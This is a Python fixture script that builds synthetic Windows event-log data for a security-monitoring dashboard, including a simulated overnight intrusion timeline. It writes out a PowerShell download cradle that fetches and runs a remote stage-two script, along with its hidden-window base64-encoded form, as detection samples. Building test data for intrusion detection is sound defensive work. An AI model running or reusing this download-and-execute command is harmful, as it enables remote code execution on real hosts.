#!/usr/bin/env python
"""Generate a deterministic, schema-valid synthetic dashboard_data.json/.js for host DEMO-PC.

Usage:  .venv\\Scripts\\python.exe tests\\fixtures\\make_dashboard_sample.py [--out DIR]

Default output: dashboard/data/ (gitignored). Exits non-zero if the result does not validate
against schema/dashboard_data.schema.json or if event evidence does not resolve.
"""
from __future__ import annotations

import argparse
import base64
import json
import random
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SCHEMA = ROOT / "schema" / "dashboard_data.schema.json"
sys.path.insert(0, str(ROOT))

OFFSET = 60  # W. Europe Standard Time, winter
END = datetime(2026, 12, 13, 0, 0, 0, tzinfo=UTC)
DAYS = 14
START = END - timedelta(days=DAYS)
BASELINE_END = END - timedelta(days=3)
HOURS = DAYS * 24
rng = random.Random(20261213)
drng = random.Random(4242)  # details/process trees only, so adding them leaves the rest of the sample unchanged
SEV_BASE = {"high": 70.0, "medium": 45.0, "low": 20.0, "info": 5.0}
PS_PATH = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
STAGE2 = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')"
STAGE2_B64 = base64.b64encode(STAGE2.encode("utf-16-le")).decode("ascii")
ENC_CMD = f"powershell.exe -NoP -W Hidden -enc {STAGE2_B64}"

CATS = ["auth", "process", "service", "persistence", "network", "firewall", "security_product",
        "scripting", "software", "device", "system", "health", "integrity", "other"]


def iso(dt: datetime) -> str:
    return dt.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def ms(dt: datetime) -> int:
    return int(dt.timestamp() * 1000)


def local(date: str, hhmm: str) -> datetime:
    """Host-local wall time -> UTC datetime."""
    h, m = (int(x) for x in hhmm.split(":"))
    y, mo, d = (int(x) for x in date.split("-"))
    return datetime(y, mo, d, h, m, tzinfo=UTC) - timedelta(minutes=OFFSET)


def to_local(dt: datetime) -> datetime:
    return dt + timedelta(minutes=OFFSET)


# --------------------------------------------------------------------------- event templates
# key: (category, subcategory, channel, provider, event_id, level, summary-format, base weight/active-hour)
TPL = {
    "logon":      ("auth", "logon", "Security", "Microsoft-Windows-Security-Auditing", 4624, 4, "Logon type {lt} {dom}\\{user} from {src}", 1.6),
    "logoff":     ("auth", "logoff", "Security", "Microsoft-Windows-Security-Auditing", 4634, 4, "Logoff {dom}\\{user}", 1.2),
    "logonfail":  ("auth", "logon_failure", "Security", "Microsoft-Windows-Security-Auditing", 4625, 4, "Failed logon for {user} from {src} ({status})", 0.0),
    "lock":       ("auth", "lock", "Security", "Microsoft-Windows-Security-Auditing", 4800, 4, "Workstation locked", 0.0),
    "unlock":     ("auth", "unlock", "Security", "Microsoft-Windows-Security-Auditing", 4801, 4, "Workstation unlocked", 0.0),
    "explicit":   ("auth", "explicit_creds", "Security", "Microsoft-Windows-Security-Auditing", 4648, 4, "Explicit credentials used for {user}", 0.1),
    "acctnew":    ("auth", "account_change", "Security", "Microsoft-Windows-Security-Auditing", 4720, 4, "User account {user} created", 0.0),
    "proc":       ("process", "process_start", "Security", "Microsoft-Windows-Security-Auditing", 4688, 4, "Process start {image} by {user}", 9.0),
    "procend":    ("process", "process_end", "Security", "Microsoft-Windows-Security-Auditing", 4689, 4, "Process exit {image}", 5.0),
    "svcstate":   ("service", "service_state", "System", "Service Control Manager", 7036, 4, "Service {svc} entered the {st} state", 3.0),
    "svcnew":     ("service", "service_installed", "System", "Service Control Manager", 7045, 4, "Service installed: {svc} ({image})", 0.0),
    "svcfail":    ("service", "service_failure", "System", "Service Control Manager", 7034, 2, "Service {svc} terminated unexpectedly", 0.05),
    "taskrun":    ("persistence", "task_run", "Microsoft-Windows-TaskScheduler/Operational", "Microsoft-Windows-TaskScheduler", 200, 4, "Task action started: {task}", 1.5),
    "tasknew":    ("persistence", "task_created", "Security", "Microsoft-Windows-Security-Auditing", 4698, 4, "Scheduled task created: {task}", 0.0),
    "netconn":    ("network", "net_connect", "Microsoft-Windows-NetworkProfile/Operational", "Microsoft-Windows-NetworkProfile", 10000, 4, "Network connected: {net}", 0.0),
    "netdisc":    ("network", "net_disconnect", "Microsoft-Windows-NetworkProfile/Operational", "Microsoft-Windows-NetworkProfile", 10001, 4, "Network disconnected: {net}", 0.0),
    "dns":        ("network", "dns_query", "Microsoft-Windows-DNS-Client/Operational", "Microsoft-Windows-DNS-Client", 3008, 4, "DNS query {dst}", 4.0),
    "rdp":        ("network", "remote_access", "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", "Microsoft-Windows-TerminalServices-RemoteConnectionManager", 1149, 4, "RDP authentication succeeded for {user} from {src}", 0.0),
    "fwadd":      ("firewall", "fw_rule_change", "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall", "Microsoft-Windows-Windows Firewall With Advanced Security", 2004, 4, "Firewall rule added: {rule}", 0.0),
    "fwblock":    ("firewall", "fw_block", "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall", "Microsoft-Windows-Windows Firewall With Advanced Security", 2011, 4, "Inbound connection blocked for {image}", 0.1),
    "avscan":     ("security_product", "av_config_change", "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender", 1000, 4, "Scan started", 0.05),
    "avdetect":   ("security_product", "av_detection", "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender", 1116, 3, "Malware detected: {threat}", 0.0),
    "avoff":      ("security_product", "av_disabled", "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender", 5001, 3, "Real-time protection disabled", 0.0),
    "ci":         ("security_product", "code_integrity", "Microsoft-Windows-CodeIntegrity/Operational", "Microsoft-Windows-CodeIntegrity", 3033, 3, "Code integrity blocked load of {image}", 0.04),
    "ps":         ("scripting", "script_block", "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell", 4104, 5, "Script block: {cmd}", 1.2),
    "ps_engine":  ("scripting", "ps_engine_start", "Windows PowerShell", "PowerShell", 400, 4, "Engine state is changed from None to Available", 0.4),
    "msi":        ("software", "install", "Application", "MsiInstaller", 11707, 4, "Installation completed successfully: {app}", 0.02),
    "wu":         ("software", "update_install", "Microsoft-Windows-WindowsUpdateClient/Operational", "Microsoft-Windows-WindowsUpdateClient", 19, 4, "Installation Successful: {app}", 0.02),
    "usb":        ("device", "device_connect", "Microsoft-Windows-Kernel-PnP/Device Configuration", "Microsoft-Windows-Kernel-PnP", 400, 4, "Device configured: {dev}", 0.05),
    "boot":       ("system", "boot", "System", "Microsoft-Windows-Kernel-General", 12, 4, "Operating system started", 0.0),
    "shutdown":   ("system", "shutdown", "System", "User32", 1074, 4, "Shutdown initiated by {user}", 0.0),
    "unexpected": ("system", "unexpected_shutdown", "System", "Microsoft-Windows-Kernel-Power", 41, 1, "The system rebooted without cleanly shutting down first", 0.0),
    "sleep":      ("system", "sleep", "System", "Microsoft-Windows-Kernel-Power", 42, 4, "The system is entering sleep", 0.0),
    "wake":       ("system", "wake", "System", "Microsoft-Windows-Power-Troubleshooter", 1, 4, "The system has resumed from sleep", 0.0),
    "crash":      ("health", "app_crash", "Application", "Application Error", 1000, 2, "Faulting application {image}, module {mod}", 0.04),
    "hang":       ("health", "app_hang", "Application", "Application Hang", 1002, 2, "The program {image} stopped interacting with Windows", 0.02),
    "diskerr":    ("health", "disk_error", "System", "disk", 7, 2, "The device \\Device\\Harddisk0\\DR0 has a bad block", 0.01),
    "genwarn":    ("health", "generic_error", "System", "Microsoft-Windows-DistributedCOM", 10016, 3, "DCOM permission was denied", 0.5),
    "cleared":    ("integrity", "log_cleared", "Security", "Microsoft-Windows-Eventlog", 1102, 4, "The audit log was cleared", 0.0),
    "timechg":    ("integrity", "time_change", "Security", "Microsoft-Windows-Security-Auditing", 4616, 4, "System time was changed", 0.0),
    "other":      ("other", "other", "Application", "Microsoft-Windows-Winlogon", 6000, 4, "Winlogon notification {n}", 0.6),
}
USERS = [("CORP", "alice"), ("CORP", "alice"), ("CORP", "alice"), ("NT AUTHORITY", "SYSTEM"), ("NT AUTHORITY", "LOCAL SERVICE"),
         ("NT AUTHORITY", "NETWORK SERVICE"), ("CORP", "svc_backup")]
IMAGES = [r"C:\Windows\System32\svchost.exe", r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
          r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Windows\explorer.exe",
          r"C:\Program Files\Microsoft VS Code\Code.exe", r"C:\Windows\System32\cmd.exe",
          r"C:\Windows\System32\conhost.exe", r"C:\Program Files\7-Zip\7zFM.exe",
          r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", r"C:\Program Files\Slack\slack.exe",
          r"C:\Windows\System32\taskhostw.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"]
SERVICES = ["Windows Update", "BITS", "Spooler", "Windows Defender", "Print Spooler", "DHCP Client", "Themes", "CryptSvc"]
DOMAINS = ["login.microsoftonline.com", "outlook.office365.com", "teams.microsoft.com", "github.com", "update.microsoft.com",
           "slack.com", "cdn.jsdelivr.net", "intranet.corp.example", "ocsp.digicert.com", "fonts.gstatic.com"]
TASKS = [r"\Microsoft\Windows\Defrag\ScheduledDefrag", r"\GoogleUpdateTaskMachineCore", r"\OneDrive Standalone Update Task",
         r"\Microsoft\Windows\UpdateOrchestrator\Schedule Scan"]
TASK_XML = ('<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
            '<RegistrationInfo><Author>CORP\\administrator</Author><URI>{task}</URI></RegistrationInfo>'
            '<Triggers><BootTrigger><Enabled>true</Enabled></BootTrigger></Triggers>'
            '<Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>'
            '<Settings><Hidden>true</Hidden></Settings>'
            '<Actions Context="Author"><Exec><Command>C:\\Users\\Public\\svch0st.exe</Command><Arguments>-k netsvcs</Arguments></Exec></Actions></Task>')


def detail_for(r: dict) -> dict:
    """Plausible raw EventData for a sample row (event_details), keyed by the row's template."""
    tpl, d = r["_tpl"], r["_d"]
    user, dom, src = d["user"], d["dom"], (None if d["src"] == "-" else d["src"])
    pid = drng.randint(400, 9000)
    data, fields, msg = {}, {}, None
    if tpl in ("logon", "logonfail"):
        lt = d["lt"] if tpl == "logon" else "10"
        data = {"SubjectUserSid": "S-1-5-18", "TargetUserName": user, "TargetDomainName": dom, "LogonType": lt, "IpAddress": src,
                "IpPort": str(drng.randint(49152, 65535)) if src else None, "LogonProcessName": "User32", "WorkstationName": "DEMO-PC",
                "AuthenticationPackageName": "Negotiate", "ProcessName": r"C:\Windows\System32\svchost.exe"}
        if tpl == "logonfail":
            data.update({"Status": "0xC000006D", "SubStatus": d["status"], "FailureReason": "%%2313"})
        else:
            data["TargetLogonId"] = "0x3e7a1"
        fields = {"user": user, "user_domain": dom, "logon_type": lt, "src_ip": src, "image": data["ProcessName"]}
    elif tpl == "proc":
        cmd = d.get("cmdline") or f'"{d["image"]}"'
        parent = d.get("parent") or r"C:\Windows\explorer.exe"
        data = {"SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-500", "SubjectUserName": user, "SubjectDomainName": dom,
                "SubjectLogonId": "0x3e7a1", "NewProcessId": hex(pid), "NewProcessName": d["image"], "TokenElevationType": "%%1937",
                "ProcessId": hex(drng.randint(400, 9000)), "CommandLine": cmd, "ParentProcessName": parent, "MandatoryLabel": "S-1-16-12288"}
        fields = {"user": user, "user_domain": dom, "image": d["image"], "cmdline": cmd, "parent_image": parent,
                  "pid_data": str(pid), "logon_id": "0x3e7a1"}
    elif tpl == "ps":
        data = {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": d["cmd"],
                "ScriptBlockId": f"{drng.getrandbits(32):08x}-1f2e-4d3c-9b8a-{drng.getrandbits(48):012x}", "Path": None}
        fields = {"script_text": d["cmd"]}
    elif tpl == "svcnew":
        data = {"ServiceName": d["svc"], "ImagePath": d["image"], "ServiceType": "user mode service", "StartType": "auto start",
                "AccountName": "LocalSystem"}
        fields = {"service": d["svc"], "service_path": d["image"], "start_type": "auto start"}
    elif tpl == "tasknew":
        data = {"SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-500", "SubjectUserName": user, "SubjectDomainName": dom,
                "SubjectLogonId": "0x3e7a1", "TaskName": d["task"], "TaskContent": TASK_XML.format(task=d["task"])}
        fields = {"user": user, "task_name": d["task"]}
    elif tpl == "rdp":
        data = {"Param1": user, "Param2": dom, "Param3": src}
        fields = {"user": user, "src_ip": src}
    elif tpl == "fwadd":
        data = {"RuleId": "{4B1C2D3E-0000-4F00-9A00-1234567890AB}", "RuleName": d["rule"], "ApplicationPath": r"C:\Users\Public\svch0st.exe",
                "Direction": "1", "Action": "3", "Protocol": "6", "LocalPorts": "4444", "ModifyingUser": "S-1-5-21-1004336348-1177238915-682003330-500",
                "ModifyingApplication": r"C:\Windows\System32\netsh.exe"}
        fields = {"rule_name": d["rule"], "image": data["ApplicationPath"], "dst_port": "4444"}
    elif tpl == "avdetect":
        data = {"Threat Name": d["threat"], "Severity Name": "Severe", "Category Name": "Trojan",
                "Path": r"file:_C:\Users\alice\Downloads\invoice_2026-12.zip->invoice.js", "Process Name": r"C:\Windows\explorer.exe",
                "Detection User": "CORP\\alice", "Action Name": "Quarantine", "Error Code": "0x00000000"}
        fields = {"threat_name": d["threat"], "file_path": r"C:\Users\alice\Downloads\invoice_2026-12.zip", "user": "CORP\\alice"}
    elif tpl == "acctnew":
        data = {"TargetUserName": user, "TargetDomainName": "DEMO-PC", "SubjectUserName": "administrator", "SubjectDomainName": "CORP",
                "SamAccountName": user, "UserAccountControl": "%%2080 %%2082 %%2084"}
        fields = {"target_user": user, "user": "administrator"}
    elif tpl == "cleared":
        data = {"SubjectUserName": "administrator", "SubjectDomainName": "CORP", "SubjectLogonId": "0x3e7a1"}
        fields = {"user": "administrator"}
    elif tpl == "dns":
        data = {"QueryName": d["dst"], "QueryType": "1", "QueryStatus": "0", "QueryResults": "198.51.100.77;"}
        fields = {"query": d["dst"]}
    elif tpl == "crash":
        data = {"_1": d["image"], "_2": "16.0.17928.20114", "_3": "66f2a1b0", "_4": d["mod"], "_5": "16.0.17928.20114",
                "_6": "c0000005", "_7": "00000000004a1b2c"}
        msg = (f"Faulting application name: {d['image']}, version: 16.0.17928.20114\nFaulting module name: {d['mod']}\n"
               "Exception code: 0xc0000005")
        fields = {"image": d["image"]}
    else:
        msg = r["summary"]
    return {"fields": {k: v for k, v in fields.items() if v is not None}, "data": data, "message": msg, "tags": [r["sub"]],
            "user_sid": "S-1-5-21-1004336348-1177238915-682003330-500" if user == "administrator" else None, "pid": pid}


def activity_factor(dt_utc: datetime) -> float:
    l = to_local(dt_utc)
    wk = l.weekday() < 5
    h = l.hour
    if wk:
        if 8 <= h < 12 or 13 <= h < 18:
            return 1.0
        if h == 12:
            return 0.4
        if 18 <= h < 23:
            return 0.25
        return 0.06
    return 0.35 if 10 <= h < 14 else 0.08


class Events:
    def __init__(self):
        self.rows = []  # dicts
        self.rec = {}
        self.by_key = {}

    def add(self, tpl: str, t: datetime, findings=None, **kw):
        cat, sub, chan, prov, eid, lvl, fmt, _ = TPL[tpl]
        d = {"lt": "2", "dom": "CORP", "user": "alice", "src": "-", "status": "0xC000006A", "image": r"C:\Windows\System32\svchost.exe",
             "svc": "Windows Update", "st": "running", "task": TASKS[0], "net": "Office-WiFi", "dst": "outlook.office365.com",
             "rule": "Allow", "threat": "Trojan:Win32/Wacatac", "cmd": "Get-Date", "app": "7-Zip 23.01", "dev": "USB Mass Storage Device",
             "mod": "ntdll.dll", "n": "1"}
        d.update(kw)
        self.rec[chan] = self.rec.get(chan, 80000 + rng.randint(0, 5000)) + 1
        user = kw.get("user") if "user" in kw else None
        self.rows.append({
            "t": ms(t), "chan": chan, "prov": prov, "eid": eid, "lvl": lvl, "cat": cat, "sub": sub, "rec": self.rec[chan],
            "summary": fmt.format(**d), "user": f"{d['dom']}\\{d['user']}" if cat in ("auth", "process") else (user or None),
            "image": d["image"] if tpl in ("proc", "procend", "svcnew", "crash", "hang", "ci", "fwblock") else None,
            "src": d["src"] if d["src"] != "-" else None,
            "dst": d["dst"] if tpl in ("dns", "netconn") else None,
            "detail": kw.get("detail"), "findings": list(findings) if findings else None, "w": kw.get("w", rng.randint(5, 11)),
            "_tpl": tpl, "_d": d,
        })
        key = self.rows[-1]["chan"] + "#" + str(self.rows[-1]["rec"])
        self.by_key[key] = self.rows[-1]
        return key


def build():
    ev = Events()
    # ---- baseline background events -------------------------------------------------------
    for h in range(HOURS):
        t0 = START + timedelta(hours=h)
        a = activity_factor(t0)
        for key, tp in TPL.items():
            w = tp[7]
            if w <= 0:
                continue
            bg = key in ("svcstate", "dns", "genwarn", "other", "ps_engine")
            exp = w * (a if not bg else 0.3 + 0.7 * a) * (1.3 if key != "proc" else 1.05)
            n = int(exp) + (1 if rng.random() < exp - int(exp) else 0)
            for _ in range(n):
                t = t0 + timedelta(seconds=rng.randint(0, 3599))
                d, u = rng.choice(USERS)
                kw = {"dom": d, "user": u, "image": rng.choice(IMAGES), "svc": rng.choice(SERVICES),
                      "st": rng.choice(["running", "stopped"]), "task": rng.choice(TASKS), "dst": rng.choice(DOMAINS),
                      "n": str(rng.randint(1, 9)), "src": rng.choice(["-", "10.0.4.21", "10.0.4.1"]) if key == "logon" else "-",
                      "lt": rng.choice(["2", "3", "5", "5", "7", "11"]) if key == "logon" else "2",
                      "cmd": rng.choice(["Get-Process", "Get-ChildItem C:\\", "Import-Module PSReadLine", "$env:PATH"])}
                ev.add(key, t, **kw)

    # ---- daily sessions ------------------------------------------------------------------
    days = []
    markers = []
    nets = {}

    def seg(day_segments, s, e, st):
        if e > s:
            day_segments.append((s, e, st))

    for di in range(DAYS):
        dstr = to_local(START + timedelta(days=di)).strftime("%Y-%m-%d")
        d0 = to_local(START + timedelta(days=di))
        wk = d0.weekday()
        j = lambda: rng.randint(-12, 12)
        plan = []  # (start_hhmm_minutes, end, state)
        if wk < 5:
            b = 7 * 60 + 52 + j()
            e = 18 * 60 + 5 + j()
            lunch = 12 * 60 + 5 + j()
            plan = [(0, b, "off"), (b, 10 * 60 + 30, "active"), (10 * 60 + 30, 10 * 60 + 40, "locked"),
                    (10 * 60 + 40, lunch, "active"), (lunch, lunch + 45, "locked"),
                    (lunch + 45, 15 * 60 + 30, "active"), (15 * 60 + 30, 15 * 60 + 50, "sleep"),
                    (15 * 60 + 50, e, "active")]
            plan += [(e, 24 * 60, "off")]
        elif wk == 5:
            plan = [(0, 10 * 60 + 5, "off"), (10 * 60 + 5, 11 * 60 + 20, "active"), (11 * 60 + 20, 11 * 60 + 35, "locked"),
                    (11 * 60 + 35, 12 * 60 + 10, "active"), (12 * 60 + 10, 24 * 60, "off")]
        else:
            plan = [(0, 24 * 60, "off")]
        # the off-hours night: Fri 2026-12-12 02:05-03:40 local
        if dstr == "2026-12-12":
            plan = [(0, 2 * 60 + 5, "off"), (2 * 60 + 5, 3 * 60 + 40, "active"), (3 * 60 + 40, 7 * 60 + 50, "off")] + \
                [(a, b2, s) for a, b2, s in plan if a >= 7 * 60 + 50]
        # normalise plan to tile the day (fix first element start after override)
        tiled = []
        cur = 0
        for a, b2, s in plan:
            a = max(a, cur)
            if b2 > a:
                tiled.append((a, b2, s))
                cur = b2
        if tiled and tiled[-1][1] < 1440:
            tiled.append((tiled[-1][1], 1440, "off"))
        segs = []
        for a, b2, s in tiled:
            s_utc = max(local(dstr, "00:00") + timedelta(minutes=a), START)
            e_utc = min(local(dstr, "00:00") + timedelta(minutes=b2), END)
            if e_utc > s_utc:
                segs.append({"start_utc": iso(s_utc), "end_utc": iso(e_utc), "state": s})
        act = [x for x in segs if x["state"] == "active"]
        active_min = int(sum((datetime.fromisoformat(x["end_utc"].replace("Z", "+00:00")) -
                              datetime.fromisoformat(x["start_utc"].replace("Z", "+00:00"))).total_seconds() / 60 for x in act))
        days.append({"date": dstr, "first_activity_utc": act[0]["start_utc"] if act else None,
                     "last_activity_utc": act[-1]["end_utc"] if act else None, "active_minutes": active_min, "segments": segs})
        # events matching the sessions
        for x in segs:
            st = datetime.fromisoformat(x["start_utc"].replace("Z", "+00:00"))
            en = datetime.fromisoformat(x["end_utc"].replace("Z", "+00:00"))
            if x["state"] == "active" and (not act or x is act[0]) and dstr != "2026-12-12":
                ev.add("boot", st - timedelta(minutes=2))
                markers.append({"t": iso(st - timedelta(minutes=2)), "kind": "boot", "label": "System boot", "ref": None})
                ev.add("logon", st, lt="2")
            if x["state"] == "active" and x is act[-1] and en < END and dstr != "2026-12-12":
                ev.add("shutdown", en)
                markers.append({"t": iso(en), "kind": "shutdown", "label": "Shutdown", "ref": None})
            if x["state"] == "locked":
                ev.add("lock", st)
                ev.add("unlock", en)
            if x["state"] == "sleep":
                ev.add("sleep", st)
                ev.add("wake", en)
                markers.append({"t": iso(st), "kind": "sleep", "label": "Sleep", "ref": None})
                markers.append({"t": iso(en), "kind": "wake", "label": "Wake", "ref": None})
        if wk < 5 and act:
            first = datetime.fromisoformat(act[0]["start_utc"].replace("Z", "+00:00"))
            net = "Office-WiFi" if wk not in (2,) else "Home-5G"
            for name, kind, st_t, en_t in [(net, "wifi", first + timedelta(minutes=1), first + timedelta(hours=9, minutes=40))]:
                ev.add("netconn", st_t, net=name)
                ev.add("netdisc", en_t, net=name)
                markers.append({"t": iso(st_t), "kind": "net_connect", "label": f"Connected to {name}", "ref": None})
                markers.append({"t": iso(en_t), "kind": "net_disconnect", "label": f"Disconnected from {name}", "ref": None})
                n = nets.setdefault(name, {"name": name, "kind": kind, "first": st_t, "last": en_t, "connects": 0})
                n["last"] = en_t
                n["connects"] += 1
            if wk in (1, 3):
                vs = first + timedelta(minutes=3)
                markers.append({"t": iso(vs), "kind": "vpn_connect", "label": "Corp VPN connected", "ref": None})
                markers.append({"t": iso(vs + timedelta(hours=8)), "kind": "vpn_disconnect", "label": "Corp VPN disconnected", "ref": None})
                n = nets.setdefault("Corp VPN", {"name": "Corp VPN", "kind": "vpn", "first": vs, "last": vs, "connects": 0})
                n["last"] = vs + timedelta(hours=8)
                n["connects"] += 1
    # one non-clean shutdown and one hotel net
    ut = local("2026-12-09", "13:14")
    markers.append({"t": iso(ut), "kind": "unexpected_shutdown", "label": "Unexpected shutdown (Kernel-Power 41)", "ref": None})
    hn = local("2026-12-11", "19:20")
    ev.add("netconn", hn, net="Hotel-Guest")
    markers.append({"t": iso(hn), "kind": "net_connect", "label": "Connected to Hotel-Guest", "ref": None})
    nets["Hotel-Guest"] = {"name": "Hotel-Guest", "kind": "wifi", "first": hn, "last": hn + timedelta(hours=2), "connects": 1}
    nets["Ethernet"] = {"name": "Ethernet", "kind": "wired", "first": START + timedelta(hours=9), "last": END - timedelta(days=5), "connects": 4}

    # ---- findings with evidence ------------------------------------------------------------
    findings = []

    def F(sev, score, rule, title, cat, attack, when, entity, why, evspec, extra=None, span_min=0, indicators=None):
        fid = f"F{len(findings) + 1:04d}"
        evid, keys = [], []
        for tpl, off, kw in evspec:
            keys.append(ev.add(tpl, when + timedelta(seconds=off), findings=[fid], **kw))
            evid.append({"type": "event", "key": keys[-1]})
        for e in extra or []:
            evid.append(e)
        off_h = 5.0 if to_local(when).hour < 7 else 0.0
        dw = 10.0 if when >= BASELINE_END else 0.0
        rest = round(score - SEV_BASE[sev] - dw - off_h, 2)
        f = {"id": fid, "rule": rule, "title": title, "severity": sev, "score": score, "attack": attack,
             "category": cat, "t_start": iso(when), "t_end": iso(when + timedelta(minutes=span_min)), "entity": entity,
             "why": why, "count": max(1, len(evid)), "evidence": evid,
             "score_parts": {"base": SEV_BASE[sev], "rarity": 0.0, "detection_window": dw, "off_hours": off_h, "indicators": 0.0,
                             "extra": max(0.0, rest), "cap": min(0.0, rest)}}
        if indicators:
            f["indicators"] = indicators
        if len(keys) > 1:
            occ = {}
            for k in keys:
                day = to_local(datetime.fromtimestamp(ev.by_key[k]["t"] / 1000, UTC)).strftime("%Y-%m-%d")
                occ[day] = occ.get(day, 0) + 1
            f["occurrences"] = dict(sorted(occ.items()))
        findings.append(f)
        markers.append({"t": iso(when), "kind": "finding", "label": title, "ref": fid})
        return f

    N = local("2026-12-12", "02:05")
    atk = "203.0.113.50"
    F("high", 94, "brute_force", f"Brute-force: 14 failed logons for 'administrator' from {atk}", "auth", ["T1110.001"], N, atk,
      "14 failures inside 10 minutes from one external address, then a success. Normally this host sees fewer than 2 failures per day.",
      [("logonfail", i * 30, {"user": "administrator", "src": atk, "status": "0xC000006A", "dom": "CORP"}) for i in range(14)] +
      [("logon", 460, {"user": "administrator", "src": atk, "lt": "10", "dom": "CORP"})], span_min=8)
    F("high", 91, "new_service", "New service 'WinUpdateHelper' installed from a user-writable path", "service", ["T1543.003"],
      local("2026-12-12", "02:31"), "WinUpdateHelper", "A service was installed whose binary lives under C:\\Users\\Public. First time this service name is seen.",
      [("svcnew", 0, {"svc": "WinUpdateHelper", "image": r"C:\Users\Public\wuh.exe"})],
      [{"type": "snapshot", "snapshot": "services", "key": "WinUpdateHelper"}],
      indicators=[{"name": "user-writable folder", "match": "\\Users\\Public\\"}, {"name": "unsigned binary", "match": None}])
    enc = F("high", 87, "suspicious_powershell", "Suspicious PowerShell: download cradle, encoded command, hidden window", "scripting",
            ["T1059.001", "T1027", "T1105", "T1564.003"], local("2026-12-12", "02:36"), ENC_CMD[:160],
            "4 event(s) with indicators: Invoke-Expression, download cradle, encoded command, hidden window.",
            [("proc", 0, {"image": PS_PATH, "user": "administrator", "cmdline": ENC_CMD, "parent": r"C:\Windows\System32\cmd.exe"})] +
            [("ps", 2 + i * 20, {"cmd": STAGE2}) for i in range(3)], span_min=2,
            indicators=[{"name": "Invoke-Expression", "match": "IEX"}, {"name": "download cradle", "match": "Net.WebClient"},
                        {"name": "encoded command", "match": "-enc " + STAGE2_B64}, {"name": "hidden window", "match": "-W Hidden"}])
    F("high", 82, "log_cleared", "Security event log cleared", "integrity", ["T1070.001"], local("2026-12-12", "02:52"), "Security",
      "Event 1102 was written, which only happens when someone clears the log. Earlier events in the Security log are gone.",
      [("cleared", 0, {})])
    F("medium", 74, "off_hours_activity", f"RDP logon outside active hours from {atk}", "auth", ["T1021.001"], local("2026-12-12", "02:22"), atk,
      "Remote Desktop logon at 02:22 local; learned active hours are 08-18.",
      [("rdp", 0, {"user": "administrator", "src": atk})])
    F("medium", 71, "new_scheduled_task", "Scheduled task '\\Microsoft\\Windows\\UpdateCheck' created", "persistence", ["T1053.005"],
      local("2026-12-12", "02:34"), r"\Microsoft\Windows\UpdateCheck", "New task mimicking a built-in path, created by a remote session.",
      [("tasknew", 0, {"task": r"\Microsoft\Windows\UpdateCheck", "user": "administrator"})],
      [{"type": "snapshot", "snapshot": "scheduled_tasks", "key": r"\Microsoft\Windows\UpdateCheck"}],
      indicators=[{"name": "user-writable folder", "match": "\\Users\\Public\\"}])
    svch = F("medium", 68, "first_seen_program", r"First-seen program C:\Users\Public\svch0st.exe", "process", ["T1036.005"],
             local("2026-12-12", "02:33"), r"c:\users\public\svch0st.exe", "Never seen in the baseline; name imitates svchost.exe; unsigned.",
             [("proc", 0, {"image": r"C:\Users\Public\svch0st.exe", "user": "administrator", "parent": r"C:\Windows\System32\cmd.exe"}),
              ("proc", 1200, {"image": r"C:\Users\Public\svch0st.exe", "user": "administrator", "parent": PS_PATH})],
             indicators=[{"name": "user-writable folder", "match": "\\Users\\Public\\"}, {"name": "unsigned binary", "match": None}])
    F("medium", 62, "av_detection", "Defender detected Trojan:Win32/Wacatac.B!ml", "security_product", ["T1204.002"],
      local("2026-12-10", "15:12"), "Trojan:Win32/Wacatac.B!ml", "Detection in the detection window; action was quarantine.",
      [("avdetect", 0, {"threat": "Trojan:Win32/Wacatac.B!ml"})])
    F("medium", 60, "egress_spike", "Egress spike: svch0st.exe sent 480 MB", "network", ["T1041"], local("2026-12-12", "02:45"),
      r"c:\users\public\svch0st.exe", "Outbound volume 40x the hourly norm, to a destination never seen before.",
      [("dns", 0, {"dst": "files.example-cdn.top"})],
      [{"type": "srum", "key": r"svch0st.exe 2026-12-12T01:00Z"}], span_min=60)
    F("medium", 59, "firewall_inbound_allow", "Inbound firewall rule added for svch0st.exe", "firewall", ["T1562.004"],
      local("2026-12-12", "02:40"), "svch0st.exe", "A new inbound allow rule opens TCP 4444.",
      [("fwadd", 0, {"rule": "svch0st inbound"})])
    F("medium", 56, "av_disabled", "Defender real-time protection disabled", "security_product", ["T1562.001"],
      local("2026-12-12", "02:29"), "Windows Defender", "Event 5001 outside active hours.", [("avoff", 0, {})])
    F("medium", 52, "account_created", "Local user 'tempadmin' created", "auth", ["T1136.001"], local("2026-12-12", "02:27"), "tempadmin",
      "No local accounts were created during the baseline.", [("acctnew", 0, {"user": "tempadmin"})])
    F("low", 46, "hourly_spike", "Hourly event spike in 'process' (z=5.1)", "process", [], local("2026-12-11", "14:00"), "process",
      "Process-start volume well above this hour-of-week's usual range.",
      [("proc", i * 40, {"image": r"C:\Windows\System32\cmd.exe"}) for i in range(6)], span_min=60)
    F("low", 44, "new_destination", "New destination 198.51.100.77:443", "network", ["T1071.001"], local("2026-12-11", "10:05"),
      "198.51.100.77", "First contact within the detection window.", [("dns", 0, {"dst": "198.51.100.77"})])
    F("low", 41, "new_device", "New USB storage device connected", "device", ["T1091"], local("2026-12-10", "11:41"),
      "USB Mass Storage Device", "Removable media not seen in the baseline.", [("usb", 0, {"dev": "SanDisk Ultra USB Device"})])
    F("low", 38, "unexpected_shutdown", "Unexpected shutdown (Kernel-Power 41)", "system", [], ut, "DEMO-PC",
